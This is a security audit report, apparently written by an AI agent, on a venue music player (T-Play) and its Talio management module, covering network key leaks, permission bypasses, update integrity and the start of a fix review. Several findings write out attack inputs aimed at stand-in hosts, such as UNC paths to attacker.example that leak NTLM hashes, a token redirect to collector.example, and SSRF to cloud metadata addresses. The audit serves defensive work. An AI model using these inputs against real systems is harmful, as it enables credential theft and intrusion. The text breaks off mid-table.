# Security and error audit: T-Play 0.5.4 and Talio's T-Play module

Audited 13 Dec 2026, read-only. No product code was changed, no commits were made, and no live service was called.
The repos audited were T-Play `/home/claude/t-play` (main, `bfc7dd6`, 0.5.4) and Talio `/home/claude/talio-enterprise-suite`
(T-Play module: `supabase/functions/talio-tplay/index.ts`, `supabase/sql/*tplay*`, `src/tplay/TPlay.tsx`).

How the findings were checked:

- Existing tests: T-Play `QT_QPA_PLATFORM=offscreen python -m pytest -q` gave 456 passed, 1 skipped. Talio
  `node tests/tplay.mjs` gave PASS.
- Proof scripts were run only on this machine and deleted afterwards:
  - **T-Play:** the real modules ran against local servers on 127.0.0.1 and an offscreen `MainWindow` with the tests' `FakePlayer`.
  - **Talio SQL:** a scratch PostgreSQL 16 on a Unix socket in `/tmp` was loaded with the real files: `2026-11-28_talio_store`,
    `2026-12-03_talio_live_store(_2)`, `access_base`, `access_paperless`, `access_hotel`, `access_office`, `access_equote`,
    `access_pages_equote`, `access_pages_erp`, then the four `tplay` files. Supabase was replaced by small stand-ins:
    `auth.uid()` from a setting, `cron`, and `esign.queue_at` writing to a table.
  - **Talio function:** the real `talio-tplay/index.ts` ran in Node 22 (`--experimental-strip-types`) against that scratch
    database. The only change was the `postgres(...)` connection line, pointed at the local socket.
- **CONFIRMED** means the vulnerable path was run and the result seen. **TRACED** means it was read in the code and not run,
  usually because it needs Windows or a real Supabase project.

Totals: High 4, Medium 8, Low 8, plus 6 ordinary bugs.

---

## Findings

### 1. High: any computer on the venue network can obtain the business network key (CONFIRMED)

- **Repo / place:** T-Play, `tplay/zones_ui.py:311-329` (`read_announcements`), `:342-349` (`ask`), `tplay/netcontrol.py:257-266`, `:284-292`.
- **Scenario:**
  1. The Zone controller page accepts any UDP packet `{"tplay":1,"port":47810..47909}` sent to port 47800.
  2. It adds the sender as a zone and at once sends `GET /status` to `sender_ip:port` with the header `X-TPlay-Key: <network key>`.
  3. Anyone on the same network can therefore collect the key with one UDP packet and a listening socket. That includes a
     hotel guest on a flat or guest Wi-Fi, or a compromised device.
  4. The key is the same on every T-Play computer of the business, and it unlocks `POST /command` on every zone: `play_stream`
     with any link, `announce` with any path, `set_plan` (overwrite the schedule), volume and pause.
  - **Proof:** a fake zone on 127.0.0.1:47905 announced itself, and the controller sent it `REAL-BUSI-NESS-KEY1`.
- **Required fix:** never send the key to a host just because it announced itself.
  - Use a challenge-response that proves the zone holds the key without revealing it. For example, the zone signs
    `HMAC(key, nonce)` and the controller signs each request `HMAC(key, method|path|body|timestamp)`, so the key never goes on the wire.
  - At least, require a typed or confirmed address before a discovered zone is polled.
  - Longer term, use TLS or at least per-request HMAC with replay protection. Today the key travels in clear text on every poll
    (see 9).
- **Test that proves the fix:** start a raw HTTP listener on 127.0.0.1:479xx that records request headers. Send the UDP
  announcement and show the Zones page. Assert that the recorded headers never contain the network key, and that a request
  signed with the right key is still accepted by `ControlServer` while a replayed or unsigned one gets 401.

### 2. High: commands and settings from Talio, the network key or a manager PIN can make the player open any local file, network share or URL scheme (CONFIRMED path; Windows SMB part TRACED)

- **Repo / place:** T-Play.
  - `tplay/ui.py:2291-2301` (`control_command` `play_stream`: only checks `"://" in link`; `announce`)
  - `tplay/ui.py:1423-1430` (`find_announcement` takes any string as a sound source)
  - `tplay/talio.py:54-94` (`clean_config`: `fallback_folder` only has a length check; `playlists` tracks unchecked)
  - `tplay/ui.py:2335-2337` (tracks kept if they have any `source`)
  - `tplay/player.py:96-97` (`_url`: local path becomes `QUrl.fromLocalFile`, anything with `://` goes to FFmpeg as is)
  - `tplay/ui.py:1314-1333` and `:1588-1594` (`tplay-backup:<path>` opens and reads any path)
- **Scenario:** these sources reach the player unchecked:
  - a Talio command from a staff account with no access record
  - a manager-PIN phone
  - a holder of the network key (finding 1)
  - a zone set-up written by a Talio manager (finding 6)

  A source such as `\\attacker.example\share\a.mp3` or `//attacker.example/share/a.mp3` (`QUrl` makes it
  `file://attacker.example/share/a.mp3`, a UNC path on Windows) makes the Windows PC connect over SMB and send the
  signed-in user's NTLMv2 hash. The same applies to `fallback_folder`, which `scan_folder` walks, and to playlist tracks.

  Other effects: `file:///…` and local paths play any audio on the PC, and `tcp://`, `ftp://` and `udp://` go to FFmpeg's
  protocol handlers. `http://192.168.x.x/...` makes the PC send GET requests into the venue LAN (SSRF): the content type
  and status come back to Talio in `backup.error` / `smooth.error`.
- **Proof:** an offscreen window accepted all of these:
  - `announce` with `\\attacker.example\share\a.mp3`, `/etc/passwd` and `file:///home/someone/private.mp3`
  - `play_stream` with `ftp://10.0.0.9/x`
  - a Talio config with `fallback_folder=\\attacker.example\share`, a playlist track on that share, a `tplay-backup:/etc/hostname`
    track, and `email_to=attacker@example.com`
- **Required fix:** one source check in T-Play, used for every remote origin (Talio config and commands, `/command`,
  `/remote/command`):
  - allow only `http`, `https`, plus `udp` and `rtp` where streams are expected
  - accept local paths only if they are inside a folder chosen on this computer (an allow-list in local settings, never
    settable from Talio)
  - reject UNC and `\\?\` paths, `file:`, `tplay-backup:` and anything with `..`
  - refuse private and link-local addresses for `play_stream` unless they are allowed locally
  - in Talio, check the same rules in `sendCmd` and in the set-up form so staff see the error
- **Test that proves the fix:** parametrised test over
  `run_talio_command`/`control_command`/`apply_talio_config` with sources `\\h\s\a.mp3`, `//h/s/a.mp3`, `file:///etc/passwd`,
  `tplay-backup:/etc/hostname`, `ftp://x`, `tcp://x:1`, `http://169.254.169.254/` and `fallback_folder=\\h\s`. Assert each is
  refused or dropped and `FakePlayer` never receives it, while `https://radio.example/stream` and a path inside the allowed
  music folder still play.

### 3. High: Talio staff with no company, or whose company name no longer matches, read and command every business's zones (CONFIRMED)

- **Repo / place:** Talio, `supabase/sql/2026-12-08_tplay_business.sql:16-24` (`my_company` returns null when the login's
  `hotel` is empty or not found by name) and `supabase/sql/2026-12-08_tplay_roles.sql:108-126` (`tplay_ok`: `mc is null` means
  no company limit).
- **Scenario:** the check fails open, so a company-less staff account reaches every business:
  - any staff login with `hotel: ""`
  - any staff login whose `hotel` holds a business name that was later renamed in `config/setup`
  - any staff login with a typo in the hotel name

  `talio.my_company()` is null for such a login, and `tplay_ok` then allows every company. The staff member reads every
  business's `tplay_state` and sends commands (`play_stream`, `announce`, `set_plan`) to their zones, which leads on to
  finding 2.
- **Proof:** in the scratch database, `staffnone` (hotel "") and `staffold` (hotel "Hotel A Old") were each able to:
  - `talio_get('tplay_state/zb')` for Hotel B
  - `talio_set('tplay_cmds/…', {"player":"zb","action":"announce","value":"\\attacker\share\a.mp3"})`

  `staffa` (hotel "Hotel A") was correctly refused.
- **Required fix:**
  - For `lvl() = 2`, fail closed: if the staff login has no company that resolves, allow no T-Play record.
  - Store the company as its number on the login (`hotelIdx`), not as a name, or resolve renames.
  - Add a data check that lists staff logins whose `hotel` does not resolve.
- **Test that proves the fix:** an SQL test on a scratch database with three staff logins (resolvable, empty, stale name). Only
  the first may read or write `tplay_*` of its company; the other two get `permission_denied` for both companies. Add the same
  case to `tests/tplay.mjs` with the mock.

### 4. High: device sign-up can be flooded, so no new T-Play can join any business, and fake players can be placed in any business's approval list (CONFIRMED)

- **Repo / place:** Talio, `supabase/functions/talio-tplay/index.ts:13`, `:53-79` (no rate limit, one global
  `MAX_WAITING = 300` counted over all businesses and including refused records, `hotel` taken from the business name the
  device sends). Clean-up only after 30 days and never for refused records: `2026-12-08_tplay_locations.sql:61-62`.
- **Scenario:** the endpoint needs no authentication.
  1. 300 requests with random tokens fill `tplay_waiting`.
  2. From then on every new genuine T-Play of every business gets `429 Too many T-Play players are waiting`.
  3. This lasts until an administrator deletes the junk records. Refusing them does not help: refused records are kept
     forever and still count.
  4. Each junk device can also claim `business_name: "Hotel B"`, so it appears in Hotel B's approval list with a chosen zone
     name, computer and "now playing". An administrator who approves the look-alike gives an attacker device that business's
     music set-up, and it can then report fake status and trigger the e-mails in finding 13.
- **Proof:** with the real function on the scratch database, 300 junk syncs were followed by a real new player getting
  `429`. 300 junk players were listed under Hotel B (`hotel = 1`).
- **Required fix:**
  - Rate-limit unauthenticated syncs per IP and per token prefix. Use a counter table or Supabase/Cloudflare rate limiting.
  - Make the waiting cap per claimed company, with a separate small "unknown business" pool, and exclude refused records.
  - Expire waiting records after hours, not 30 days, when never approved, and delete refused ones after a period.
  - Show admins the first-seen IP and mark self-claimed business names as unverified.
- **Test that proves the fix:** a Node test that runs the function against a scratch database. 300 junk syncs claiming
  Hotel B must not cause a 429 for a new device claiming Hotel A. The 301st sync from one IP within a minute gets 429.
  Refused records do not count towards the cap.

### 5. Medium: join codes can be guessed with no limit, and once known they never expire and work any number of times (CONFIRMED)

- **Repo / place:** Talio, `supabase/functions/talio-tplay/index.ts:36-52`; codes from `src/tplay/TPlay.tsx:74-75`
  (8 symbols from a 32-symbol alphabet, about 2^40). The server accepts any code of 6 or more characters.
- **Scenario:** there is no rate limit, delay or lockout, and every wrong guess gets the same 403. Locally, 500 guesses took
  0.4 s. With many locations the chance of a hit grows in proportion. Anyone who sees a code (it is printed, copied into
  chats, or photographed at the bar) can:
  - add unlimited zones to that business, each "already approved" with no administrator step
  - set the business's zone list, alerts and e-mails at will

  A refused device can also rejoin with the code (the code path runs before the `refused` check).
- **Proof:** 500/500 wrong guesses were answered 403 with no throttling. `"abcd efgh"` joined Hotel B at once.
- **Required fix:**
  - Rate-limit join attempts per IP, and globally per location after N failures.
  - Let codes expire (for example after 7 days) or cap their uses (for example 10 joins), with a "joined by code" notice to
    the business's administrators.
  - Require at least 8 characters on the server.
  - Treat a code join from a refused hash as refused.
- **Test that proves the fix:** a function test where 20 wrong codes from one IP give 429 afterwards. A code past its expiry or
  use count gives 403 `join_error`. A refused hash with a valid code stays refused.

### 6. Medium: a "library only" (approved_only) manager can bypass the limit by writing the zone's set-up (CONFIRMED)

- **Repo / place:** Talio, `supabase/sql/2026-12-08_tplay_roles.sql:131-152` (`tplay_staff_write`: for `tplay_players` it only
  checks that the changed keys are `config*`; `approved_only` is checked only for `tplay_cmds`).
- **Scenario:** a location manager marked "Only the music library (no typed links)" is refused `play_stream`. They can still
  `talio_update('tplay_players/<zone>', {config: …})` with:
  - playlists and schedule items pointing at any link
  - `fallback_folder`, and announcements with any path (finding 2)
  - `email_to` set to their own address (zone alerts then go to them)
  - `remote_on`, `auto_update: false`

  The player applies the new `config_version` at its next sync.
- **Proof:** in the scratch database, `mgra` (manager, `approved_only: true`) was refused the `play_stream` command but
  stored `config.playlists.Lounge=[http://evil/x.mp3]`, a stream schedule item and `fallback_folder=\\attacker\share` on zone `za`.
- **Required fix:**
  - When `approved_only` is true, `tplay_staff_write` must refuse `tplay_players` changes unless every playlist and
    announcement source in the new `config` comes from the company's `tplay_lib`.
  - Better: refuse `config` writes from approved_only managers and let them apply only library items and scenes.
  - Limit the keys a manager may change (no `email_to`, `remote_on`, `auto_update`, `fallback_folder`).
- **Test that proves the fix:** an SQL test: an approved_only manager writing `config` with a typed link, a `fallback_folder` or
  an `email_to` gets `permission_denied`. Writing a library playlist into `config` succeeds.

### 7. Medium: a property administrator of one business can give another business's staff manager rights (CONFIRMED)

- **Repo / place:** Talio, `supabase/sql/2026-12-08_tplay_roles.sql:88-94` (`tplay_my_access` reads `tplay_access/<username>`
  with no company check) and `:120-122` (zone check only). Writes are checked only on the record's own `hotel` field
  (`rec_ok`).
- **Scenario:** a property admin of Hotel A creates `tplay_access/<a Hotel B staff username>` with `hotel: 0` (their own
  company), `role: "manager"`, and `zones: [<a Hotel B zone id>]`. The Hotel B staff member then passes `tplay_staff_write` as a
  manager and changes the Hotel B zone's set-up. The same move can also lock any other business's staff out of every zone, by
  creating a record with empty `zones`, and that needs no zone ids. Zone ids are random but appear in printed staff QR links
  (`#tplay-staff=<id>`).
- **Proof:** `admina` (`adminHotel 0`) wrote `tplay_access/staffb`. `staffb` (Hotel B), refused before, then stored
  `config: {"volume":100}` on Hotel B's `zb`.
- **Required fix:**
  - In `talio_set` and `talio_update` for `tplay_access/<u>`, require `p_data.hotel` to equal the company of `logins/<u>`.
  - In `tplay_my_access`, ignore a record whose `hotel` is not the caller's own company.
- **Test that proves the fix:** an SQL test: admin of A writing `tplay_access/<B staff>` gets `permission_denied`. A record
  planted directly with `hotel=A` for a B staff member has no effect on that member's reach.

### 8. Medium: phone remote PINs can be guessed or sniffed (TRACED; race CONFIRMED only with a widened window)

- **Repo / place:** T-Play, `tplay/netcontrol.py:137-152` (`_role`), `:225` (listens on `0.0.0.0`), `tplay/ui.py:3497`
  (PIN of 4 or more characters).
- **Scenario:**
  - **Guessing:** PINs are 4-digit by default, and the only brake is 5 wrong tries per minute per source IP. An attacker on
    the venue network who rotates addresses (IP aliases, IPv6 privacy addresses) gets 5 guesses per address per minute; with
    20 addresses the 10,000 PINs take under two hours.
  - **Race:** the count is read, compared and appended without a lock. A test where the PIN lookup took 1 ms compared 23
    PINs in one burst from one address; at normal speed the burst stayed at 5.
  - **Lockout:** the per-IP lockout also lets anyone lock out a staff phone behind the same NAT.
  - **Memory:** `failures` never forgets an IP, so many addresses grow memory.
  - **Sniffing:** the PIN goes in clear HTTP on every 3-second poll, so anyone on the same Wi-Fi can read it.
  - **Reach:** the manager PIN reaches `play_stream` with any link and `announce` with any path (finding 2).
- **Required fix:**
  - Use a lock around the failure count, plus a global failure budget (for example 20 per minute for all addresses) with an
    exponential lock and an on-screen alert.
  - Require 6-digit PINs.
  - Prune `failures`.
  - Exchange the PIN once for a random session token: an HttpOnly cookie for that page, valid for a shift.
  - Bind only to the chosen interface.
  - Limit manager actions to streams and announcements already in the zone's settings.
- **Test that proves the fix:** start `ControlServer` with a 4-digit PIN. 200 parallel wrong guesses from one address and
  100 sequential guesses across 30 fake `client_address` values must compare at most the global budget of PINs (count calls to
  `pins()`). A manager `play_stream` with a link that is not in the zone's streams gets 403.

### 9. Medium: zone control and the phone remote run over plain HTTP on every network interface (TRACED; documented in netcontrol.py)

- **Repo / place:** T-Play, `tplay/netcontrol.py:12-13`, `:225`, `:284-292`.
- **Scenario:** the network key (zone control) and PINs (remote) are sent in clear text, and the commands have no integrity
  or replay protection. A guest on a flat venue Wi-Fi can read them passively and replay `/command`. The docstring says to use
  a VPN between buildings, but inside one building the risk stays.
- **Required fix:** per-request HMAC (see 1) with a timestamp and nonce, and session tokens (see 8). Optionally, TLS with a
  certificate pinned per business. Warn in Settings when the computer's network looks shared.
- **Test that proves the fix:** a captured `/command` request replayed after 60 s, or with a changed body, is refused with 401.

### 10. Medium: update integrity depends only on an optional digest from the same GitHub answer; a missing digest means no check, and an old partial file is reused (CONFIRMED)

- **Repo / place:** T-Play, `tplay/updater.py:160-162` (digest optional), `:201-206` (check only `if digest startswith
  "sha256:"`), `:218-220` (`.part` of the right size is taken as complete), `:272` (macOS helper strips quarantine),
  `packaging/macos/entitlements.plist` (`disable-library-validation`), `.github/workflows/build.yml:86,274` (signing and
  notarization are skipped when the secrets are missing).
- **Scenario:**
  - **No real signature:** releases install silently and automatically (`auto_update` defaults to True). There is no
    publisher signature check (Authenticode / codesign / minisign); the SHA-256 comes from the same GitHub API answer as the
    file. Whoever can publish a release on `srayu2100-max/T-Play` (a stolen token or CI secret) can push code to every venue PC.
  - **No digest:** when an asset has no `digest` field, nothing is checked at all.
  - **Old partial file:** a `.part` left in `<settings>/updates/` with the expected size is installed without downloading. The
    name is the same for every version.
  - **Gatekeeper:** on macOS the helper removes the quarantine flag, so Gatekeeper never checks the new app.
- **Proof:** a release with no digest was offered and downloaded with no check. A planted `T-Play-Windows-Setup.exe.part`
  (`OLD-OR-PLANTED!!!…`) of the announced size was returned as the update file.
- **Required fix:**
  - Sign releases with a key whose public half is built into T-Play (minisign or Ed25519 over the asset's SHA-256), and
    refuse updates without a valid signature.
  - On Windows also check the Authenticode signer of `T-Play-Windows-Setup.exe` before running it. On macOS run
    `codesign --verify --deep --strict` and `spctl -a` on the mounted app instead of stripping quarantine.
  - Name partial files by version and digest, and delete other `.part` files.
  - Refuse to install when the digest is missing.
- **Test that proves the fix:** in `tests/test_updater.py`:
  - a release without a digest or signature is refused (ValueError)
  - a correctly signed fake release is installed
  - a stale `.part` of the announced size but wrong content is refused

### 11. Medium: the offline cache has no size limit per download, so a playlist link can fill the disk (CONFIRMED)

- **Repo / place:** T-Play, `tplay/cache.py:62-90` (reads until the server stops; the limit is enforced only after the file is
  complete, and `keep=[path]` keeps the oversize file).
- **Scenario:** a playlist track such as `https://…/song.mp3` that is really an endless stream or a huge file, sent by a Talio
  manager or the remote, is downloaded ahead of time (`download_ahead`) until the disk is full. The cache limit (1–500 GB) is
  never applied while the download runs. A full disk then breaks settings saves and recordings.
- **Proof:** with a 1 MB cache limit, a 40 MB answer with no Content-Length was saved and kept whole.
- **Required fix:**
  - Stop a download when it passes `min(cache limit, a per-song cap such as 500 MB)` or a declared Content-Length, and when
    free disk space falls below a reserve.
  - Refuse answers whose content type is not audio or video.
- **Test that proves the fix:** the same local server: `Cache.download` raises and leaves no file, the `.part` included, once
  the cap is passed, and a normal 2 MB song still downloads.

### 12. Medium: an imported settings file can redirect the Talio device key and switch on remote control (CONFIRMED)

- **Repo / place:** T-Play, `tplay/ui.py:3436-3461` (`import_settings` takes every exported key with only a type check),
  `tplay/settings.py:102-104` (`NOT_EXPORTED`) and `:243-250` (`update`, with no ranges or link checks).
- **Scenario:** "settings files" are passed around between venues. A crafted one can set:
  - `talio_url` to an attacker host: the device token is kept, because it is not exported, and is then sent as
    `Authorization: Bearer` on the next sync
  - `talio_on`, `control_on` with the attacker's `network_key`, `remote_on` with a known `staff_pin`
  - `stream_low_links` to `file:` links (the Talio path checks these, the import path does not)
  - out-of-range numbers (volume 900, max_volume -5, crossfade 99999)

  Export in turn writes the network key and both PINs into the file. The warning mentions only the key.
- **Proof:** `Settings.update` with an export-shaped dict took all 10 keys, and the next sync would go to
  `https://collector.example/tplay` with the kept token.
- **Required fix:**
  - Never import `talio_url`, `talio_on`, `control_on`, `network_key`, `remote_on`, the PINs, `smtp_*` or `start_at_login`;
    or list them in the confirmation dialog.
  - Run imports through the same `clean_config` rules as Talio (ranges, link schemes).
  - Leave PINs out of exports, or warn about them.
- **Test that proves the fix:** import a file with these keys and assert `talio_url`, `network_key`, PINs and `control_on` are
  unchanged, `stream_low_links` drops `file:` links, and numbers outside `RANGES` are dropped.

### 13. Low: device-written text goes into Talio's offline e-mails (CONFIRMED)

- **Repo / place:** Talio, `supabase/sql/2026-12-08_tplay_locations.sql:56` (`device.computer` raw, not shortened) and
  `supabase/functions/talio-tplay/index.ts:116` (`device: obj(b.device)` stored as sent, up to the 1 MB body).
- **Scenario:** any approved device, including one joined with a leaked code (finding 5) or approved by mistake (finding 4),
  can set `device.computer` to many lines of text. For example: "URGENT: your Talio password expired, sign in at https://…".
  Talio's own mail service sends this to the business's alert addresses when the device goes quiet.
- **Proof:** after one sync with such a `computer` and a past `last_seen`, `talio.tplay_watch()` queued an e-mail containing
  the planted lines. A 900 KB device record was stored as is.
- **Required fix:**
  - In the function, keep only known `device` fields, each shortened (as is done for the waiting list) with newlines removed.
  - In `tplay_watch`, use `left(regexp_replace(…, '[\r\n]+', ' ', 'g'), 120)`.
  - Cap `status` / `alerts` sizes per field.
- **Test that proves the fix:** a function test: after a sync with a 10 KB multi-line `computer`, the stored value is at most
  120 characters on one line, and the queued e-mail text holds no newline from it.

### 14. Low: a remote M3U, PLS or XSPF playlist can point at local files and network shares (CONFIRMED on Linux; Windows TRACED)

- **Repo / place:** T-Play, `tplay/playlist.py:107-113` (`resolve` keeps absolute paths even when the playlist came from a
  web link) and `:162-163` (XSPF `file://` becomes a local path).
- **Scenario:** a radio station's or an attacker's `.m3u` lists `/etc/…`, `C:\Users\…` or `\\host\share\x.mp3`. On Windows
  T-Play then reads local audio files or makes SMB connections (NTLM hash, see 2).
- **Proof:** `parse_m3u(…, "https://radio.example/list.m3u")` returned `/etc/passwd` unchanged, and `parse_xspf` returned
  `/home/user/secret.mp3`.
- **Required fix:** in `resolve`, when `base` is a URL, accept only http(s) or relative references. Drop absolute paths,
  drive letters, UNC paths and `file:`.
- **Test that proves the fix:** these entries are dropped from a playlist whose base is `https://…`, and relative entries
  still resolve against the URL.

### 15. Low: secrets are stored readable by other local users on Linux and macOS (CONFIRMED on Linux)

- **Repo / place:** T-Play, `tplay/settings.py:192-221`, `tplay/backup.py:26-29`, `tplay/streambackup.py:100-103`.
- **Scenario:** these files are created `0644` in a `0755` folder:
  - `settings.json` and `settings.bak.json`, holding `smtp_password`, `talio_token`, `telegram_token`, `line_token`,
    `network_key` and PINs
  - 30 days of copies in `backups/`
  - the recording `key`

  Any other account on a shared Linux player box or Mac can read them. Windows `%APPDATA%` is per-user and not affected.
- **Required fix:** create the config folder `0700` and write these files with `os.open(…, 0o600)`. Fix the mode of existing
  files at start.
- **Test that proves the fix:** after `Settings.save()`, `backup.make()` and `computer_key()` under umask 022, every file is
  `0o600` and the folder `0o700` (skip on Windows).

### 16. Low: the stream recorder follows redirects with no limit (CONFIRMED)

- **Repo / place:** T-Play, `tplay/streambackup.py:365-367` (`_record_once` recursion with no hop count; `smooth.py:104` has
  `hops < 5`).
- **Scenario:** a station, or an attacker link via Talio, answering with a redirect loop makes the recorder send about 1,000
  requests per attempt until `RecursionError`. With the backoff this repeats about every minute while the stream is set, which
  hammers the station and the venue line.
- **Proof:** 988 requests, then `RecursionError`.
- **Required fix:** a hop limit of 5, as in `smooth.py`.
- **Test that proves the fix:** a local server that always redirects: `_record_once` raises `OSError` after at most 6 requests.

### 17. Low: a "view" (read-only) Talio account can send T-Play commands (CONFIRMED; Talio-wide design)

- **Repo / place:** Talio, `supabase/sql/2026-12-03_talio_live_store_2.sql:54-57` (`view` and `interact` are both level 2)
  together with `tplay_cmds wr 'interact'`.
- **Scenario:** a member with `level = 'view'` and a staff role that has T-Play edit can create commands. Only the role's page
  permissions limit them, not the "view" level.
- **Proof:** the member `viewer` (level view) wrote `tplay_cmds/v1` (volume 100).
- **Required fix:** either map `view` to a level below write rules, or document that `view` means nothing on the server and
  rely on role permissions alone.
- **Test that proves the fix:** a `view` member's `talio_set('tplay_cmds/…')` gets `permission_denied`.

### 18. Low: the player-box setup installs the AppImage without any integrity check (TRACED)

- **Repo / place:** T-Play, `packaging/player-box/setup-player-box.sh:39-43`.
- **Scenario:** the script runs as root and downloads whatever `releases/latest` points at (TLS only), with no SHA-256 or
  signature check. It is the same trust problem as finding 10, at install time. It also prints the new user's password to the
  terminal.
- **Required fix:** verify the release signature or digest before `chmod 755`. Offer key-based login instead of printing a
  password.
- **Test that proves the fix:** a shellcheck plus a bats test with a fake release whose digest does not match: the script exits
  non-zero and leaves no AppImage.

### 19. Low: the single-instance socket name can be guessed and taken first (TRACED)

- **Repo / place:** T-Play, `tplay/zones.py:57-61` and `tplay/__main__.py:58-74`.
- **Scenario:** the `QLocalServer` name is `sha1(user|folder)`, so it can be predicted. On a shared Linux or macOS machine
  another user can create the socket first. T-Play then believes another copy is running, sends "show" and exits, so it never
  plays.
- **Required fix:** put the socket in a per-user `0700` runtime folder (`XDG_RUNTIME_DIR` or the config folder) and check the
  peer's user id.
- **Test that proves the fix:** with a foreign-owned socket at the expected path, T-Play still starts (or reports the conflict)
  instead of exiting silently.

### 20. Low: zone names from network announcements can stop alert e-mails (CONFIRMED in part)

- **Repo / place:** T-Play, `tplay/zones_ui.py:415,428` (subject built from `zone_name(address)`), `tplay/mailer.py:59-61`.
- **Scenario:** a zone name with a line break (from a UDP announcement or a zone's status) makes `EmailMessage` raise
  `ValueError` when the subject is set. That alert is then not sent. There is no header injection (Python refuses it), but
  alerts can be suppressed.
- **Proof:** setting `Subject` to `"…\r\nBcc: x"` raised `ValueError`.
- **Required fix:** replace control characters in names before building subjects and bodies.
- **Test that proves the fix:** an alert for a zone named `"Bar\r\nX"` is sent with the subject `"T-Play: Bar X needs attention"`.

---

## Ordinary bugs found along the way

- **B1. Relative redirects fail (CONFIRMED).** `tplay/smooth.py:104-106` and `tplay/streambackup.py:365-367` pass the raw
  `Location` header to `urlparse` and connect to its host. `Location: /real` gives
  `AttributeError: 'NoneType' object has no attribute 'rfind'`, so stations that redirect with a relative link can be neither
  buffered nor recorded.
  - **Fix:** `urljoin(url, location)` and accept only http(s).
  - **Test:** a local server with `302 Location: /real`; both readers reach `/real`.
- **B2. Imported numbers are not range-checked (CONFIRMED).** For example, `max_volume=-5` gives a volume slider range of
  (0, -5), and `crossfade_s=99999` fades for a day. See finding 12.
  - **Test:** import with values outside `RANGES`; they are dropped.
- **B3. Waiting records never go away (TRACED).** Refused waiting records are never deleted and count towards `MAX_WAITING`
  (`index.ts:60`), so over time a real business reaches 429 by itself. See finding 4.
- **B4. Silent update of an all-users install (TRACED, needs Windows).** The installer has `PrivilegesRequired=lowest` and
  `PrivilegesRequiredOverridesAllowed=dialog`. A silent `/VERYSILENT` update started by a standard user, of a copy installed
  "for all users" in Program Files, probably installs a second per-user copy in `%LOCALAPPDATA%\Programs` instead of updating
  the first, because no `/ALLUSERS` is passed and the HKLM uninstall key is not used for the directory.
  - **Fix:** pass `/ALLUSERS` or `/CURRENTUSER` to match `install_kind`, found from where `unins000.exe` lives. When the
    install is all-users and T-Play is not elevated, show "an administrator must update" instead.
- **B5. Feed listener count is not locked (TRACED).** In `tplay/smooth.py:222,261`, `feed.listeners += 1` and `-= 1` run on
  server threads without the lock. A lost update can let the idle check stop a station someone is listening to, or keep one
  forever. `SmoothServer.ids` also gains a new id every time a station's feed is made again, and never drops old ones.
  - **Fix:** change the count under `feed.cond`, and reuse the id.
- **B6. Slow function work (TRACED).** In `supabase/functions/talio-tplay/index.ts:92-98`, each sync can carry 100 results,
  and each costs a `get` plus a `put`, one after another. That is 200 database round trips per request for an approved
  device, while only 30 are kept.
  - **Fix:** take the first `MAX_RESULTS` only, and update them with one `update … where path = any(…) and data->>'player' = id`.

Checked and found sound:

- TLS verification is on everywhere (`net.ssl_context`).
- The Talio URL is forced to https except for localhost.
- The update and download hosts are allow-listed, and redirects are checked.
- The local stream servers bind to 127.0.0.1, use random tokens compared with `hmac.compare_digest`, and the delay server
  only accepts a 16-hex folder name, so there is no path traversal.
- XSPF refuses DOCTYPE and ENTITY.
- `/remote/*` needs a custom header, so a cross-site form cannot reach it and there is no CSRF.
- The device token is 256-bit and only its SHA-256 is stored.
- Command results are only accepted for the device's own commands.
- Every SECURITY DEFINER function looked at sets `search_path = ''`.
- In TPlay.tsx, device-supplied text (titles, `remote.link`, stream names) is rendered as React text, and the only
  `dangerouslySetInnerHTML` is the QR SVG, built only from module coordinates. No XSS was found.
- The `#tplay-staff=` id is checked by a regex and resolved only among the zones the server returns.
- There is no zip or tar extraction in the app. The Linux updater's `tar -xzf` runs on a file whose digest was checked, when
  the release has a digest (see 10).

---

## Not verified here: must be tested by a person

1. **Windows NTLM leak (findings 2 and 14).** On a Windows 10/11 venue PC, send `announce` with `\\<test-host>\share\a.mp3`
   from Talio (or the manager PIN) while Responder or `smbserver.py` runs on a test host. Confirm whether Qt/FFmpeg opens the
   UNC path and an NTLMv2 hash arrives. Repeat with `fallback_folder` and a playlist track.
2. **Silent update of an all-users install (B4).** Install "for all users" as admin, then trigger an automatic update as a
   standard user. Check which folder is updated, whether a second copy appears, and where the login entry points.
3. **Real Supabase rules.** Run the SQL tests of findings 3, 6, 7 and 17 against a staging Supabase project with the real
   order of applied migrations (several `access_*` files redefine `talio.allowed`; the order used here was alphabetical).
4. **Edge rate limits.** Check whether Supabase or Cloudflare in front of `talio-tplay` already limits request rates. That
   changes how fast findings 4 and 5 can be exploited, but not whether they are possible.
5. **Network exposure at a venue.** At a real venue, check whether guest Wi-Fi can reach the T-Play PC on 47800 UDP and
   47810-47909 TCP (findings 1, 8 and 9). Many venues have one flat network.
6. **FFmpeg protocols.** Check which protocols Qt's FFmpeg backend in the shipped build allows (for example `tcp:`, `ftp:`,
   `concat:`, `subfile:`, HLS with local segments) when a `play_stream` link is given. Check whether any of them can read
   local files back into something Talio shows.
7. **Code signing.** Confirm that the release workflow actually has the Windows and Apple signing secrets, and whether
   published assets carry a GitHub `digest` (finding 10).
8. **macOS.** With `disable-library-validation`, check whether a dylib placed in the user's writable app copy is loaded.

---

# Round 3: review of the security fixes

Reviewed 13 Dec 2026, read-only. Branches reviewed:

- T-Play `claude/security-fixes` (5 commits on `bfc7dd6`)
- Talio `claude/tplay-security` (3 commits on `b98cb6d`)

I did not trust the workers' reports. Everything below was re-run here, and the proof scripts and the scratch database were
deleted afterwards.

**Test runs:**

- **T-Play:** `QT_QPA_PLATFORM=offscreen python -m pytest -q`: 525 passed, 1 skipped.
- **Talio browser test:** `node tests/tplay.mjs`: PASS, 0 failures.
- **Talio SQL:** a scratch PostgreSQL 16 was rebuilt with every Talio file in the same order as round 1, plus
  `2026-12-13_tplay_security.sql`. `tests/tplay_security.sql` gave 36 PASS and 0 FAIL.
- **Talio function:** `tests/tplay_function.mjs` against that database gave PASS (23 checks).
- **Round 1 proofs:** my round 1 proof scripts were run again against the new code: zone key leak, command sources, M3U,
  cache, redirects, update, permissions, import, PIN, the SQL rules, and the function flood and join code checks. New proofs
  were written for the questions in the review request.

## Status of the round 1 findings

| # | Status | Evidence |
|---|--------|----------|
| 1 Network key leak | **Fixed** (CONFIRMED) | The fake zone now receives only `X-TPlay-Auth: ts;nonce;sig`; the key is in no header. The controller refuses answers without a valid `X-TPlay-Proof`. Leftover issue: replay (R3-9). |
